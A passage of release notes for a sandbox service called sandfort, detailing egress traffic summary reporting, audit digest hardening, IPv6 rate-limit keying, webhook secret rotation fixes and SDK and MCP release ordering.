`tests/test_egress_report_ack_b5.py`, `tests/test_egress_summary_seal_b5.py` and `tests/test_egress_report_setting_b5.py`.
- B5 phase 2b storage (lane R120-W1-A, not yet released, nothing reads or writes these tables yet). Migration `0032` (after `0031`, revision `0030` stays retired) adds `egress_reporters` (one row per proxy process, with its loss interval), `egress_summary_buckets` (the counts of one sandbox in one window until its audit row is written, keyed by sandbox, window start and window end, so a change of window size never mixes two sizes in one row) and `egress_summary_state` (one row with `closed_through` and `written_through`, seeded at the epoch). The repositories `egress_summary.py`, `egress_watermarks.py` and `egress_reporters.py` in `src/sandfort/db/repositories/` are reached through `egress_summary(uow)` and `egress_reporters(uow)`, and the frozen `UnitOfWorkPort` is unchanged. Every stored count saturates at 2^53 - 1, a ninth proxy process in one bucket sets `lossy` instead of growing the list, bucket row locks are taken by one `ORDER BY` on the full key in the database for the report path and the closer alike, and the window lock is a transaction advisory lock on Postgres with its own key (`WINDOW_LOCK_KEY`, not the host admission key). A lock wait past the transaction's `lock_timeout` (transaction-scoped on Postgres) or past the SQLite `busy_timeout` raises `EgressLockTimeout`, and `advance_watermarks` returns false on a lock timeout or a busy SQLite database and leaves both watermarks as they were. It rolls its session back to do so, so it must be the only work in its unit of work. `clear_losses` and `prune` lock reporter rows ordered by `instance_id` in the database. What a user must do: run `alembic upgrade head` (the image command does it). Limits: `alembic downgrade 0031` drops the three tables and every count not yet written into an audit row. `loss_unattributed` and `loss_events` are lifetime totals of a reporter row and are not reset when its loss interval is replaced or cleared. Tests first in `tests/test_migration_0032_b5.py`, `tests/test_db_tables_b5.py`, `tests/test_egress_summary_store_b5.py`, `tests/test_egress_reporters_store_b5.py` and, on a Postgres container, `tests/test_egress_summary_store_pg_b5.py` (shared holders cannot starve the closer, reversed writers never deadlock, both lock statements keep key order under an ICU collation).
- B5 phase 3 closer (lane R120-W2-F, internal only, not yet wired into the app, nothing to configure or migrate beyond `0032`). New `src/sandfort/workers/egress_summary.py`: `EgressSummaryCloser.close_once()` and a 60 s `PassLoop` write one `sandbox.egress_summary` audit row (actor `system`, target the sandbox, details exactly `window_start`, `window_end`, `allowed`, `denied`, `unknown`, `dropped`, `cap_hits`, `carried`, `carried_from`, `lost`, `complete`) per bucket of a closed window that has any decision or any `lost`, then delete the bucket. Step 0 moves both watermarks under the window lock with a 5 s lock timeout; a busy lock logs a warning with the lag and steps 1 to 3 still run with the stored values, and a warning names the org of the oldest bucket while `written_through` lags `closed_through` by more than two windows. Step 1 writes per window and org in batches of at most 50 buckets per unit of work, reads reporters by id, asks the successor floor once per pass, window and instance, and skips a failing (org, window) group for the rest of the pass, so other orgs and later windows are still written and the kept buckets are written once by a later pass. One log line per pass, window and instance gives the rows that list it. Step 2 clears loss intervals strictly behind `written_through`, step 3 deletes reporters unseen for 7 days (never by count) and warns above 4096 rows. Limits: rows appear only in processes that run workers once a later lane wires the closer, a window closes 605 s after its end on the database clock, a batch that fails on every pass holds every loss interval in place until it is written, and the stored `window_end` is used, never the configured size. On a busy SQLite database the watermarks read after step 0 can fail: the pass then warns with the lag unknown and ends without raising, and the next pass reads them again. A batch whose delete removes another number of buckets than it locked fails before its commit and is retried by a later pass.
- B5 phase 2b report route (lane R120-W2-E, not yet released, off by default). `POST /internal/egress/v1/reports` (`src/sandfort/api/routes/egress_report.py`, out of the spec) is mounted only when SANDFORT_EGRESS_REPORT_ROUTE_ENABLED is true and the egress secret is set, otherwise it answers 404. It checks the `X-Sandfort-Egress-Auth` header before it reads a byte: a bad, stale or replayed header (the MAC is remembered for 65 s, at most 65536 entries, the oldest dropped first) is an unsigned 401. Then it reads at most 256 KiB in at most 10 s (413, 408), checks the body hash and the freshness again, and applies the body in one unit of work (`src/sandfort/services/egress_reports.py`): counts by class into the window of the tally end, a closed window carried into the open one, ids that do not exist, sandboxes deleted more than 24 h ago and sandboxes without an egress allowlist ignored, losses stored on the reporter row. The answer is a signed ack, or a signed 422 reject for a verified body outside the shape, which also extends a known instance's loss interval. At most 16 body reads and 4 applies run per api process, and a lock wait past 2 s or a database error is an unsigned 503 that the proxy resends. A refused report request without an `Authorization` header does not count toward the auth failure limit, as for the policy route. The text guard no longer reads the report body (`UNREAD_PATH` in `src/sandfort/api/middleware/body_limit.py`), and the body limit still counts it. The policy, report and SCIM mounts moved to `src/sandfort/api/optional_routes.py` with the same conditions. `deploy/k8s/ingress.yaml` answers 404 for `/internal/` on the `sandfort-api` Ingress. What to do: nothing until a proxy sends reports. An operator who copies the example Ingress should keep the new `/internal/` rule. The rule is a server snippet, so it needs snippet annotations to be allowed on the ingress-nginx controller. It was not verified whether a controller that forbids them rejects the Ingress or drops the annotation, so where they are off, block the path another way. Limits: a request through the public api host gets the Ingress 404, also from a sandbox whose egress allowlist names that host. The edge rule does not cover the api pod itself, which runs with hostNetwork: node port 8000 serves the route to the node network and to a sandbox on a host without the host-setup.sh INPUT guard, and there only the MAC protects it. The seen set and the places are per api process, so with several api replicas a replayed request can reach another replica once within its freshness window (30 s either way of the api clock), where it is classified as a resend and counts nothing twice. No proxy sends reports yet and no closer writes audit rows from the stored counts yet (later lanes).
- B5 phase 4, the proxy report client and the proxy stop (lane R120-W2-G, not yet released, the report route that would answer it is not mounted by this change). New `src/sandfort/egress/report_queue.py`, `report_answers.py`, `report_client.py` and `stop_signal.py`. With `SANDFORT_EGRESS_REPORT_S` above 0 the proxy seals its tally every interval and posts it to `/internal/egress/v1/reports` on the `SANDFORT_EGRESS_POLICY_URL` base, signed with the report request key, as `application/json` without an `Authorization` header, each send and the capped read of its answer bounded together by `SANDFORT_EGRESS_REPORT_TIMEOUT_S`, so an answer dripped a byte at a time ends at that timeout and is sent again. One body is in flight at a time, a body takes its seq at first send and keeps it until a verified answer, and bodies are split at 1024 entries and 256 KiB. An answer is decided only by a body whose response signature verifies for that request, never by the status code: an ack for the seq in flight resolves it, anything else is sent again under the same seq with a fresh nonce, without a limit, a signed reject moves the body to `unattributed_lost` (three in a row start a probe state with one probe at most every 300 s), and a signed conflict moves it to the lost ledger per sandbox under a new instance id at seq 1. Waiting bodies hold at most 65536 entries, the oldest are discarded into the lost ledger, and the ledger goes out first as a lost-only body whose `lost_age_s` reaches back to the tally start. An entry outside a wire limit is sent as its lost total. SIGTERM and SIGINT now stop the proxy in order: close the listener, wait up to 2 s for handlers that are not relaying and cancel the rest, seal and freeze the tally, send the rest and a final heartbeat within the report timeout, then cut the tunnels and abort the sockets that still did not close, such as one whose peer stopped reading. A fault in the report stop is logged with its traceback, counts as no `final`, and the tunnels are cut all the same. `final` is true only when every earlier body was acknowledged, no handler had to be cancelled and nothing was counted after the stop seal. New series on the existing metrics listener: `sandfort_egress_report_sends_total{result}`, `sandfort_egress_report_lost_decisions_total`, `sandfort_egress_report_queue_entries` and `sandfort_egress_report_reject_state`, and the three B21 counters are unchanged. What a user must do: nothing while `SANDFORT_EGRESS_REPORT_S` stays 0 (the default), and then the stop only adds the signal handling: SIGTERM now ends the proxy with exit 0 after the stop steps instead of the process dying by the signal, and a second signal during the stop does nothing. Before turning reports on, give the proxy a stop grace period of at least 2 + `SANDFORT_EGRESS_REPORT_TIMEOUT_S` + 1 seconds (13 s at the default of 10, 33 s at the maximum of 30, which is above the Kubernetes default of 30 s, and compose stops after 10 s unless `stop_grace_period` is raised), and upgrade the api with the report route before the proxy. Limits: a report waits for the next tick after an unanswered send, so with a stalled api the queue grows to its bound and then loses the oldest decisions into the ledger. A handler cancelled at the stop counts nothing and withholds `final`. Any peer that can open a connection to the proxy port and leave a request unfinished makes that stop look unclean (no `final`), which marks the stop window and the successor's first window incomplete. A relaying tunnel is cut without a count after the final report. Tests first in `tests/test_egress_report_queue_b5.py`, `tests/test_egress_report_ledger_b5.py`, `tests/test_egress_report_client_b5.py`, `tests/test_egress_report_answers_b5.py`, `tests/test_egress_report_stop_b5.py`, `tests/test_egress_report_client_proxy_b5.py` and `tests/test_egress_report_metrics_b5.py`.
- B5 phases 2b to 4 wired together (lane R120-W3-H, not yet released, not breaking). New `src/sandfort/api/egress_wiring.py` builds the egress summary closer (`EgressSummaryCloser`, window size from `SANDFORT_EGRESS_SUMMARY_WINDOW_S`) and now holds `node_egress_ready`, which `sandfort.api.wiring` still exports. `wiring.py` puts the closer on `app.state` and `app._start_workers` starts it with no flag in every process that runs workers (roles all and worker), never in the api role, and stops it on shutdown. Once started it writes one `sandbox.egress_summary` audit row per bucket of a closed window, every 60 s. New end-to-end tests run the tally, the report client, the real app with its full middleware stack on SQLite and the closer together in four scenarios: row counts equal the tally and the audit chain verifies, a signed reject makes the proxy's window row incomplete (a loss interval touches the window), a second sender under the client's instance id gives the client a conflict whose decisions end in `lost` and are counted once, and an unreachable api with an overflowing queue ends in an incomplete row for the window whose bodies were discarded. What a user must do: nothing. The report route stays off by default (`SANDFORT_EGRESS_REPORT_ROUTE_ENABLED`) and no proxy sends reports unless `SANDFORT_EGRESS_REPORT_S` is above 0, so with both off a pass writes no audit row and no log line unless the database is busy or more than 4096 reporter rows exist. Each pass still updates the watermark row, runs the loss-interval clear and the reporter prune, and on SQLite takes the write lock a few times for a short moment every 60 s per worker process. Limits: a worker process whose database has not been migrated to 0032 logs a failing closer pass every 60 s until it is. Tests first in `tests/test_egress_summary_wiring_b5.py` and `tests/test_egress_summary_e2e_b5.py`.
- Docs for B5 phases 2b to 4 (lane R120-W4-I, documentation only, nothing to migrate or configure, not yet released and not on the hosted beta). `docs/governance.md` gets the `sandbox.egress_summary` row in the action table, the report route in the audit exception list and a section Egress traffic summaries: the details keys, `dropped` against `lost`, what `complete` means and what it does not, the missing row, `carried_from`, the three losses that no row marks, rows 10 to 12 minutes after a window and only for sandboxes with an `egress_allowlist`, and the two ways the marks over-count. `docs/operations.md` gets Egress traffic summaries: the four settings, the upgrade order, the downgrade of migration `0032`, the report route limits and its unsigned answers, the closer log lines, the proxy stop and its grace period (13 s with the defaults and 33 s at the largest timeout, and 33 s is above the Kubernetes default of 30 s), NTP, the new proxy metric series and what a database restore does. `docs/security.md` gets Egress traffic summary reports: the powers of a holder of the egress secret, positions B to E, no node binding, no confidentiality of the hop, the unclean stop that any peer reaching the proxy port can cause (it marks rows and never changes a count), and how the route is kept off the public host (the Ingress rule, node port 8000 of the `hostNetwork` api pod). `docs/egress-v2-design.md` section 16 gets its status line and 16.11, which lists where the code differs from the design text.
#### Release preparation for v0.1.0-beta.97 (after tag v0.1.0-beta.96)
- Ops (`deploy/redeploy-beta.sh`, `tests/test_landing_pages_r97.py`, not breaking). `deploy_landing` now ships `privacy.html` in the `sandfort-landing` ConfigMap and checks it with a `wait_live` line, because the page was in `site/sitemap.xml` and answered 404 live. The new test ties every `site/*.html` page to a ConfigMap key and a `wait_live` line (`og-image.html` is the source of the served png and `404.html` is nginx's internal error page, both excluded with a comment). Only the tests that read the private script skip when it is absent, so the tests that read `site/` alone (the page list, the excluded pages, the sitemap) run in the public tree too.
- CLI (`cli/pyproject.toml`, `tests/test_cli_sdk_floor_r97.py`, not breaking). The CLI requires `sandfort-sdk>=0.1.0b97` instead of a bare `sandfort-sdk`. It imports `DependantKeysWarning`, `KeyRotationError` and `sandfort_sdk.issues` at load, which `0.1.0b96` lacks, so a new CLI next to an old SDK failed every command with ImportError.
- Docs (documentation only, nothing to migrate). `docs/operations.md` says that a create with `egress_tls` answers 409 without `SANDFORT_EGRESS_TLS_SECRET`, that an old image on a database at a newer revision stops in alembic under the image command (`alembic upgrade head && exec sandfort-server`, so with the compose file or `docker run` without a command) instead of starting, while the Kubernetes kit overrides the command (`deploy/k8s/api.yaml`) and an old image starts there against a schema it does not know, that no released proxy terminates TLS and a create with `egress_tls` answers 409 in jobs mode in any case, and has a per-revision note for `0031` with the two ways back (restore the dump, or `alembic downgrade 0029` with the new image first). `docs/beta-terms.md` no longer says "not on the beta `0.1.0b96`" (a beta that runs `0.1.0b97` made it stale) and points at `GET /v1/status`, with `tests/test_beta_terms_r119.py` in step. `README.md`, `sdk/python/README.md`, `sdk/typescript/README.md`, `docs/connect-guide.md` and `integrations/skills/sandfort-sandbox/SKILL.md` name the versions of the release (`sandfort-sdk` 0.1.0b97, `sandfort-mcp` 0.1.3 with 19 tools, `@sandfort/sdk` 0.3.0 on npm).
- Docs (draft notice only, nothing sent). `marketing/pilot/notice-2026-12-beta-terms-amendment.md` gets part 4, the client-facing lines for the changes of rounds 115 to 119 that break or change an answer: `egress_tls` 409 and 422, `sandbox.issue_reported` to open webhook filters, the `event_types` 422, the `hmac_sha256` field of the `stdin` digest, IPv6 /64 keying, the credentialed git pull and symref sweep, encoded path 400, export `--force`, key rotation against an older server, and the CLI floor, and the compile-time break of `@sandfort/sdk` 0.3.0 (`ApiKeyInfo` has the required fields `sharedVolumeLabels` and `platformAdmin`, and `ApiKeyListStatus` includes `"expired"`). The webhook line says the server disables an endpoint after 50 failed delivery attempts in a row and tries each delivery up to six times, and the `egress_tls` line says a reset answers 502 `DRIVER_ERROR`.
- Runbook (`.context/deployment.md`). The release section is rewritten for this release: dump the database before the redeploy, `rollback` alone cannot return to `0.1.0b96` after migration `0031`, run `redeploy-beta.sh api` and never `egress` as a separate target afterwards (it retags `sandfort-egress:previous`), build the wheels and the MCP wheel from the tag, and do not reuse an older export directory. The push of `main` and the tag comes before the redeploy, because the api step refuses a HEAD that is not `origin/main`, and the after-checks name the proxy, docs and landing probes and the order of the client notice. `README.md` says the Python SDK version comes from the git tag, so a checkout without `v0.1.0-beta.97` or a newer tag cannot install the CLI from the tree.

#### Round 119 (after tag v0.1.0-beta.96)
- B191 (`sandfort-mcp` 0.1.3, release metadata only, nothing is published and no registry command was run). `mcp_server/pyproject.toml` raises the `sandfort-sdk` floor from `>=0.1.0b95` to `>=0.1.0b97`, because `create_sandbox(snapshot_only=...)` exists in the SDK only after 0.1.0b96 and the MCP `create_sandbox` tool sends the flag when it is true, so `snapshot_only=True` against an older SDK raised `TypeError`. The next public tag is v0.1.0-beta.97 and the wheel version follows the tag. The version in the source tree moves from 0.1.2 to 0.1.3 in `mcp_server/pyproject.toml`, `server.json` (the registry `version` and the package `version`), the plugin pin in `integrations/skills/sandfort-sandbox/.mcp.json` (`sandfort-mcp==0.1.3`) and `MCP_VERSION` in `tests/test_mcp_annotations_g18.py`; `tests/test_mcp_server_r92.py` and `tests/test_mcp_server_fs.py` follow. Publishing order this forces: the registry publish of `sandfort-mcp` 0.1.2 is still pending and can only use the `server.json` of `f081f82d` (it says 0.1.2 there, this tree says 0.1.3), so it is run first from that checkout or dropped in favour of 0.1.3. Then `sandfort-sdk` 0.1.0b97 on PyPI, then `sandfort-mcp` 0.1.3 on PyPI, since the 0.1.3 wheel cannot be installed without it, then the registry entry for 0.1.3 from this `server.json`. The plugin pin `sandfort-mcp==0.1.3` does not resolve before `sandfort-mcp` 0.1.3 is on PyPI, so the skills mirror and the Agensi zip are not synced before that step. The published `sandfort-mcp` stays 0.1.2 until then. Test first: `tests/test_mcp_sdk_floor_b191.py` (the floor is at least 0.1.0b97, the SDK in the tree takes `snapshot_only`, the four version strings agree).
- B181 (mypy gate covers the CLI and the Python SDK, lane R119-D, documentation, test and export list only, no product code changed, nothing to migrate). `mypy --strict cli/src/sandfort_cli` (58 source files) and `mypy --strict sdk/python/src/sandfort_sdk` (52 source files) both exit 0, so the gate text in `AGENTS.md` (Build / Test / Run Commands and the integrator gate sentence), `CLAUDE.md` (the Verify line) and `README.md` (the Development block) now names both next to `mypy --strict src/sandfort`. The CLI check is written as `MYPYPATH=sdk/python/src mypy --strict cli/src/sandfort_cli`, because `sandfort_sdk` is not installed next to the server and without `MYPYPATH` the CLI check reports 74 import errors. `tests/test_mypy_gate_b181.py` pins the three targets in the three files and requires `MYPYPATH` on every CLI command (a command that lacks it, or a gate line that is commented out, fails the test), and is listed in `EXCLUDES` in `scripts/export_public.sh` because it reads `CLAUDE.md`, which the public export does not ship, and `AGENTS.md`, which the public export replaces with `scripts/export/AGENTS.public.md`. That public template still lists only `mypy --strict src/sandfort`, so a public contributor does not yet see the CLI and SDK targets (tracked as a new finding, not changed here). The CI workflow line is an owner step and is not part of this change.
- B190 (auth failure limiter keys an IPv6 client on its /64, lane R119-A, not yet released). `AuthFailureLimitMiddleware` (`src/sandfort/api/middleware/auth_failure_limit.py`) used the raw peer host as the key of its failure budget, so an IPv6 client that rotated addresses inside its routed /64 got a fresh budget of `SANDFORT_AUTH_FAILURE_LIMIT_PER_MINUTE` failures per address. It now takes the key from `peer_bucket_key` (`src/sandfort/api/peer_key.py`), like the sign-on exchange limiter since B174: an IPv6 peer counts as its /64, an IPv6 address that carries an IPv4 address (IPv4-mapped, 6to4, Teredo, the NAT64 prefix `64:ff9b::/96`) as that IPv4 address, an IPv4 peer and a peer text that is not an address as themselves, an address in the local-use translation prefix `64:ff9b:1::/48` as its exact address, and a request without a peer keeps the shared `unknown` key. BREAKING for a client that relies on one failure budget per IPv6 address inside a /64, which now shares one budget, and for a 6to4, Teredo or NAT64 client, whose budget is now the one of its IPv4 address. Migration: none for IPv4 clients, and a deployment that turns the limit on should expect 429 `RATE_LIMITED` sooner for several clients behind one /64 and may put its own limit at the edge. A block covers the whole /64 and refuses a valid key too, so a host in a /64 shared with other clients (instances in one cloud subnet, pods on one node) can keep the others refused with bad keys: leave the limit off, or put it at the edge, when clients share a /64. The limit stays per api process, and behind a proxy that `SANDFORT_FORWARDED_ALLOW_IPS` does not name the proxy is the peer. `docs/operations.md` and `docs/security.md` describe the key. Tests first in `tests/test_auth_failure_limit_ipv6_b190.py`.
- B192 (keyed digest of exec stdin and of a listed code run's argv, lane R119-B, BREAKING for a client that reads the digest). The first `toolbox.process.execute` row kept `stdin` as an unsalted `redacted-sha256` digest and its exact byte length for every organization, and the `toolbox.process.code_run` row of an organization listed in `SANDFORT_EXEC_TRANSCRIPT_ORG_IDS` kept the unsalted digest of its argv under `args`, so anyone with audit read access could confirm a guessed short secret by hashing it. Both values are now wrapped in `KeyedInput` (`src/sandfort/api/routes/toolbox/process_audit.py`) and stored by the recorder (`redact_details` in `src/sandfort/services/audit.py`, the digest in the new `src/sandfort/services/audit_digest.py`) as `{"hmac_sha256": "redacted-hmac-sha256:<hex>", "length": <bytes>}`, where the digest is HMAC-SHA256 under the organization's key `HMAC-SHA256(derived, "org:" + org_id)`, `derived` is `HMAC-SHA256(chain_key, "sandfort/audit/input-digest/v1")` and `chain_key` is `SANDFORT_AUDIT_CHAIN_KEY` read from the process environment, the same source as the chain's row hash, so every api process with the same setting gives the same value for one organization. The recorder binds the key to the organization of the row it writes, so a principal of another organization cannot compute a candidate's value with an exec of its own and compare it, and a `KeyedInput` is keyed wherever it sits in the details (in a list or a nested mapping too) and refused without the row's organization. Without the chain key the entry is `{"length": <bytes>}` and no digest is stored. A missing stdin is still `null`. Rows written before are not rewritten and keep `sha256`, and `audit-verify` passes over old and new rows. Limits: whoever holds the chain key can still compute the value of a candidate input, a principal with `toolbox` and `audit:read` in the same organization can confirm a guess with one exec per guess, equal inputs give equal values within one organization, and the exact byte length is still stored. Other digested keys (`command`, `code`, `cmd`, `token`, the `args` of an execute and of an unlisted code run) keep their unsalted digest. `docs/governance.md` and `docs/audit-for-reviewers.md` replace the B187 text with this behaviour, and the stdin sentence of `docs/security.md` and `docs/connect-guide.md` says the same. Migration: a client that read `details.stdin.sha256` (or `details.args.sha256` of a listed code run) reads `hmac_sha256` instead, which it cannot recompute without the chain key, and must accept an entry with only `length`. Tests first: `tests/test_exec_stdin_digest_b192.py`, and the stdin assertions in `tests/test_audit.py` and `tests/test_exec_transcript_b1.py` now expect the length-only entry (their app fixtures clear `SANDFORT_AUDIT_CHAIN_KEY`, so an exported key does not change them).
- B195 (one log line for an unexpected upload error, lane R119-B, not breaking). `DeferredAudit.settle` (`src/sandfort/api/middleware/request_id.py`) described the error with `audit_outcome_for(error)`, which logs `unhandled error` for an exception no handler maps, and the security headers middleware then logged the same error again when it answered the 500. An upload whose archive write raised such an error logged two lines. The settle now passes `log_unknown=False`, like the exec completion row (B178), so the handler that answers logs it once. The `error` row with `supersedes` is written as before. Reproduced first in `tests/test_deferred_audit_log_b195.py` (two lines before the fix, one after).
- Docs, B179 (lane R119-E, documentation only, nothing to migrate, no code changed, not yet released). `docs/beta-terms.md` no longer says that the audit events never hold the command text. Section 4 and section 10 now say that from release 0.1.0b97 (not on the beta `0.1.0b96`) the audit event of a command or a code run holds the command text only for an organization the operator lists in `SANDFORT_EXEC_TRANSCRIPT_ORG_IDS`, that the list is empty by default and an organization is listed only when it asks, that the text is redacted by a pattern list and cut at 512 characters, that control characters other than tab and newline and a fixed list of characters a viewer shows as nothing are written as visible escapes while a character outside that list and a look-alike letter are stored as sent, that a secret in a form the list does not know is stored, and that for a listed organization the digest describes the stored text and not what ran (`src/sandfort/exec_transcript.py`, `src/sandfort/services/exec_transcript_audit.py`). Section 10 also says that a listed organization gets a second event, `toolbox.process.execute.completed` or `toolbox.process.code_run.completed`, with the result and no output, that only a command that exited carries an exit code, that the write is best effort and that a replay of a keyed call writes none (`src/sandfort/api/routes/toolbox/process_audit.py`). Review fixes: the release wording and the limits above were added after the first review. `tests/test_beta_terms_r119.py` pins the wording.
- Docs, B180 (lane R119-E, documentation only, nothing to migrate, no code changed, not yet released). `docs/beta-terms.md` section 9 now names every read that leaves an event, each with its own release. From `0.1.0b92`, which is on the beta `0.1.0b96`, a list and a verify of audit events leave at most one `audit.read` event per key, call type and hour and an export leaves one `audit.exported` event (round 108, `src/sandfort/services/audit_reads.py`, `src/sandfort/api/routes/audit.py`). From release 0.1.0b97, not on the beta, listing the issue reports of a sandbox leaves one too, per key and hour across all sandboxes, without naming the sandbox (`src/sandfort/api/routes/sandbox_issues.py`). The first version of this edit put the issue listing under the earlier release and was fixed in review. `tests/test_beta_terms_r119.py` pins both release markers.
- Docs, B145 (lane R119-E, draft notice only, nothing sent, not yet released). `marketing/pilot/notice-2026-12-beta-terms-amendment.md` now lists the characters the stored command text escapes since B186 (the Default_Ignorable_Code_Point set, every space separator other than U+0020, and the three characters U+2800, U+1D159 and U+16FE4 that a font draws blank, checked in `src/sandfort/services/exec_transcript_audit.py`) and has its own bullet on `stdin`: never stored as text, its byte length and, until release 0.1.0b97, an unsalted sha256 digest, from then an HMAC-SHA256 under a per-organisation key derived from the audit chain key (`hmac_sha256`, prefix `redacted-hmac-sha256:`, with the exact length) or the byte length alone when no chain key is set, and the same for the `args` of a code run only for an organisation listed for command text, while the `args` of a command and of an unlisted code run keep an unsalted sha256. The round 119 integration checked that bullet against the merged code of B192 and corrected it (the per-organisation key, the marker and the `args` of an unlisted code run), and its drafting note carries its own owner flag. The notice stays "Status: draft, not sent". `tests/test_notice_beta_terms_amendment_w1l12.py` pins it and compares the escaped set with the code constants.

#### Round 118 (after tag v0.1.0-beta.96)
- Internal: `scripts/check_lane.py` is the mechanical acceptance check for a lane branch before it is merged (allowed files, symlinks and gitlinks, file size, protected paths, secrets in added lines, branch ancestry, named exceptions) with a `--leftover-processes` mode, and `AGENTS.md` now routes lanes through multi-agent workflows in git worktrees (`cco run` stays optional). The check also covers every commit of the branch and the commit messages, measures file size over the whole scope of the ratchet against the base, and finds leftover processes by working directory. No product behavior changes.
- R118-A, webhook rotation follow-ups (B170, B176, B183, B184, B185, additive, not breaking). B183: a delivery attempt now takes the current secret and the rotation columns from one SELECT of one endpoint row (`endpoint_with_rotation` in `src/sandfort/db/repositories/webhooks.py`). Before, two SELECTs could see a rotation half (possible on Postgres READ COMMITTED) and sign with the old secret twice while leaving the new one out. An attempt that read the row just before a rotation still carries only the old signature, also right after a rotation with `expires_in_s` 0. B176 and B185: after an attempt the dispatcher no longer writes the whole endpoint back from a copy read before. It runs narrow UPDATEs instead (`reset_failure_count` and `count_failure` in the new `src/sandfort/db/repositories/webhook_endpoint_state.py`): the failure count is changed in SQL and `enabled` is only switched off at 50 failures, so a `PATCH` of `url`, `enabled` or `event_types` that lands while an attempt runs is kept, and a re-enable that reset the count meanwhile is counted from. `webhook.endpoint_disabled` is audited only when that conditional UPDATE switched an enabled endpoint off, so an operator disable made meanwhile is not audited as one by failures. B184: each gc pass first clears `previous_secret` and `previous_secret_expires_at` of every endpoint whose window ended, in every org, whatever the driver (`src/sandfort/workers/gc.py`, `GcReport.webhook_secrets_cleared`). It never touches the current secret or an open window, so the compare-and-swap of a rotation is unchanged. B170: the endpoint answer (`EndpointResponse`) has a new nullable field `previous_secret_expires_at`. `GET /v1/webhooks/{endpoint_id}`, the list and the `PATCH` answer set it while a rotation window is open, and it is null otherwise and on the create and delete answers. The field is computed in the route from the rotation columns, the frozen `WebhookEndpointRecord` is unchanged. `openapi/sandfort.v1.json` and `site/docs/openapi.json` (and its sha256 sidecar) are regenerated, the operation and path counts do not change. The SDKs and the CLI read the endpoint answer field by field and ignore the new field. `docs/governance.md` describes the sweep, the field and the narrow writes. Tests first: `tests/test_webhook_dispatch_consistency_b183.py` and `tests/test_webhook_previous_secret_cleanup_b184.py`.
- R118-A review fixes (B176, B185 and B184 follow-ups, not breaking). The `PATCH` side of B176 and B185: `PATCH /v1/webhooks/{endpoint_id}` no longer writes the whole endpoint back from the copy it read at its start. It writes only the fields its body names (`patch_endpoint` in `src/sandfort/db/repositories/webhook_endpoint_state.py`), so a failure count or an automatic disable at 50 failures that the dispatcher writes while the `PATCH` runs is kept. Before, on Postgres READ COMMITTED, a `PATCH` of only `event_types` or `url` could switch an endpoint the dispatcher had just disabled back on and put back an old failure count. A `PATCH` with `"enabled": true` resets the failure count only when the endpoint is still disabled at the moment the `PATCH` writes, decided in SQL. The `changed` and `failure_count_reset` audit details still describe the change against the endpoint as the `PATCH` read it. B184: the sweep of expired previous secrets moved to `ExpiredSecretSweep` in `src/sandfort/services/webhook_rotation.py`. The gc still runs it on every pass, and the webhook dispatcher now also runs it at most once every 300 s, so the clearing no longer stops when `SANDFORT_GC_ENABLED` is false. Only a process that runs neither worker keeps an expired previous secret in the row until the next rotation or the deletion of the endpoint. A failed sweep is logged and does not end the dispatcher pass. `docs/governance.md` says both. Tests first in `tests/test_webhook_dispatch_consistency_b183.py` and `tests/test_webhook_previous_secret_cleanup_b184.py`.
- Fixed, exec audit follow-ups (B186, B187, B188, B189, B178, lane R118-B, the escaping and the completion row are not yet released, so nothing to migrate). B186: the stored `command_text` of an organization listed in `SANDFORT_EXEC_TRANSCRIPT_ORG_IDS` now also escapes the whole Unicode Default_Ignorable_Code_Point set (the Hangul fillers U+115F, U+1160, U+3164 and U+FFA0, the variation selectors U+FE00 to U+FE0F and U+E0100 to U+E01EF, the combining grapheme joiner U+034F, the Khmer inherent vowels, the Mongolian variation selectors and the reserved default-ignorable code points), every space separator other than U+0020 (such as U+00A0 and U+3000), the Braille blank U+2800, the musical symbol null notehead U+1D159 and the Khitan small script filler U+16FE4, as `\uHHHH` or `\UHHHHHHHH` with the B146 rules. Before this a Hangul filler used as a Python name, or a payload carried in variation selectors, was stored as sent and showed as nothing (`src/sandfort/services/exec_transcript_audit.py`). B188: the completion row is written by a task of its own, so a second native cancellation of the request no longer drops the `cancelled` row. The write goes on and the server logs the cancellation, and a write that is itself cancelled logs `completion audit row of <id> not written: cancelled`. B189: a cancellation that lands after the first `toolbox.process.execute` or `toolbox.process.code_run` row was committed, while its unit of work closes, now writes the `cancelled` completion row too. One that lands during that commit writes no completion row and logs that the first row may not be kept (`src/sandfort/api/routes/toolbox/process_audit.py`). This is a fixed list, so a character outside it that a font draws as blank is stored as sent. B178: an unexpected error is now logged with one `unhandled error` line for every organization. Before, the security headers middleware and the generic error handler each logged it, and for a listed organization the completion row logged it a third time. The middleware now marks the request it logged, the handler skips its line for a marked request, and the completion row does not log (`audit_outcome_for` takes `log_unknown`, `src/sandfort/api/errors.py`, `src/sandfort/api/security_headers.py`). An error after a streamed answer started, and an error in the worker app, which has no generic handler, keep their one line. B187, docs only: `docs/governance.md` no longer names `stdin` as a channel that leaves no trace. It says that the row keeps an unsalted digest of stdin and its exact byte length for every organization, so a guessed short stdin secret can be confirmed by anyone with audit read access, and names `env` as the channel whose values are not kept. `docs/audit-for-reviewers.md` says the same. Tests first: `tests/test_exec_transcript_invisible_b186.py`, `tests/test_exec_completion_cancel_b188.py` and `tests/test_unhandled_error_logged_once_b178.py`.
- Client exports and documentation (lane R118-C, B168, B169, B171, B172, client side, no server change, the OpenAPI spec is not touched). B168: `KeyRotationError` and `DependantKeysWarning` are now exported from the root of the Python SDK (`sandfort_sdk`), while `KeyRotationError` was already exported from the TypeScript entry point (B163) and `DependantKeysWarning` there is only the type string of a process warning (code `SANDFORT_DEPENDANT_KEYS`), not a class. They are the same classes that `sandfort_sdk.api_keys` still re-exports, so existing imports keep working. B172: the MCP `create_sandbox` tool takes `snapshot_only` and passes it to the SDK when it is set (`mcp_server/sandfort_mcp_sandboxes.py`), and the Python SDK README now describes `snapshot_only`. The tool needs a `sandfort-sdk` that has the argument (the next release), and a server without the field answers 422. The tool sends `snapshot_only` only when it is true, like the SDK, so `false` or unset keeps working with a `sandfort-sdk` older than the argument (0.1.0b96 on PyPI). Before the next `sandfort-mcp` release the `sandfort-sdk` floor in `mcp_server/pyproject.toml` must be raised to the release that has `snapshot_only`. The `sandfort-mcp` version, its dependency floor and `server.json` are not changed in this lane.
